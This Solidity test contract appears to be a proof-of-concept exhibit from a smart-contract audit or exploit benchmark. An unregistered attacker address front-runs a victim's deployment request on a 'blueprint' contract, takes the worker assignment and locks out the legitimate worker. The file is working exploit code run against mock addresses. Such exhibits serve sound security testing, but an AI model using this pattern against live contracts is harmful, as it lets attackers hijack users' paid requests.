// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_213_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = address(0xB0B);
        address attacker = address(0xBAD);
        address legitWorker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setupPayments();

        // A normal worker registers a public key.
        vm.prank(legitWorker);
        blueprint.setWorkerPublicKey(hex"1234");

        mockToken.mint(victim, 200e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 200e18);

        bytes32 projectA = keccak256("projectA");
        bytes32 reqA = _createRequest(victim, projectA, "proposalA");

        bytes32 projectB = keccak256("projectB");
        bytes32 reqB = _createRequest(victim, projectB, "proposalB");

        // Before attack: a legitimate worker can claim a fresh request.
        bytes memory dataA = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", projectA, reqA
        );
        vm.prank(legitWorker);
        bool okBefore = _probe("submitDeploymentRequest", address(blueprint), dataA);
        assertTrue(okBefore, "legit worker should claim before attack");

        // Attacker has never registered a public key and is not whitelisted.
        bytes memory dataB = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", projectB, reqB
        );
        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(dataB);
        assertTrue(ok, "attacker claim failed");

        (, address assignedWorker) = blueprint.requestDeploymentStatus(reqB);
        assertEq(assignedWorker, attacker, "attacker not assigned as worker");

        // After attack: the legitimate worker's fresh claim on reqB is blocked.
        vm.prank(legitWorker);
        bool okAfter = _probe("submitDeploymentRequest", address(blueprint), dataB);
        assertFalse(okAfter, "legit worker should be blocked after attack");
    }

    function _setupPayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _createRequest(address victim, bytes32 projectId, string memory proposal)
        private
        returns (bytes32)
    {
        vm.prank(victim);
        return blueprint.createAgentWithToken(
            projectId, proposal, address(0), "server", address(mockToken)
        );
    }
}
